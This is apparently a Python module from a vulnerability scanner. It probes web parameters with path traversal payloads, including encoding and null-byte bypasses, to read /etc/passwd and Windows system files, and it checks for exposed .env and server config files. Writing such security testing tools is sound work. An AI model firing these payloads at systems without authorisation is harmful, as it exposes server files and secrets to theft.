"""
RedForge — Directory Traversal / Path Traversal / LFI Module
Tests for Local File Inclusion via path traversal payloads.
OWASP A01:2021 — Broken Access Control
"""

from backend.core.plugin_loader import BaseModule


class DirectoryTraversalModule(BaseModule):
    MODULE_NAME = "directory_traversal"
    MODULE_CATEGORY = "Broken Access Control"
    MODULE_DESCRIPTION = "Tests for path traversal / local file inclusion vulnerabilities"
    OWASP_MAPPING = "A01:2021 Broken Access Control"
    DEFAULT_SEVERITY = "high"

    TRAVERSAL_PAYLOADS = [
        ("../../../etc/passwd", "root:", "Linux passwd file"),
        ("..\\..\\..\\windows\\system.ini", "[fonts]", "Windows system.ini"),
        ("....//....//....//etc/passwd", "root:", "Double-encoding bypass"),
        ("..%252f..%252f..%252fetc/passwd", "root:", "Double URL-encode bypass"),
        ("..%c0%af..%c0%af..%c0%afetc/passwd", "root:", "UTF-8 overlong bypass"),
        ("/etc/passwd%00.jpg", "root:", "Null byte injection"),
        ("....//....//....//etc/hosts", "localhost", "Linux hosts file"),
        ("..\\..\\..\\boot.ini", "[boot loader]", "Windows boot.ini"),
    ]

    COMMON_PARAMS = ["file", "path", "page", "template", "include", "document",
                     "folder", "dir", "load", "read", "view", "content", "filename"]

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting directory traversal scan against {target_url}")

        total = len(self.COMMON_PARAMS) * len(self.TRAVERSAL_PAYLOADS)
        completed = 0

        for param in self.COMMON_PARAMS:
            for payload, indicator, desc in self.TRAVERSAL_PAYLOADS:
                try:
                    test_url = f"{target_url.rstrip('/')}?{param}={payload}"
                    response = await self.request_engine.get(test_url)
                    body = response.text.lower() if response else ""

                    if indicator.lower() in body and response.status_code == 200:
                        self.add_finding(
                            title=f"Path Traversal via '{param}' Parameter ({desc})",
                            description=(
                                f"The parameter '{param}' is vulnerable to path traversal. "
                                f"The payload '{payload}' successfully retrieved a system file, "
                                f"indicated by the presence of '{indicator}' in the response. "
                                f"This allows an attacker to read arbitrary files from the server."
                            ),
                            severity="high",
                            evidence={
                                "url": test_url,
                                "parameter": param,
                                "payload": payload,
                                "indicator": indicator,
                                "response_snippet": body[:500],
                            },
                            remediation=(
                                "Validate and sanitize file path inputs. Use a whitelist of allowed files. "
                                "Implement chroot or jail the application's file access. "
                                "Never use user input directly in file system operations."
                            ),
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        )
                except Exception:
                    pass

                completed += 1
                self.update_progress(completed / total)

        # Also test direct path access
        direct_paths = ["/.env", "/etc/passwd", "/WEB-INF/web.xml", "/conf/server.xml"]
        for path in direct_paths:
            try:
                url = f"{target_url.rstrip('/')}{path}"
                response = await self.request_engine.get(url)
                if response.status_code == 200 and len(response.text) > 10:
                    if any(ind in response.text.lower() for ind in ["root:", "password", "db_", "secret", "<web-app"]):
                        self.add_finding(
                            title=f"Sensitive File Accessible: {path}",
                            description=f"The path {path} returned a 200 OK with potentially sensitive content.",
                            severity="high",
                            evidence={"url": url, "status": response.status_code, "snippet": response.text[:300]},
                            remediation="Block direct access to sensitive configuration files via web server rules.",
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                        )
            except Exception:
                pass

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"Directory traversal scan complete — {len(self.findings)} findings")
        return self.findings
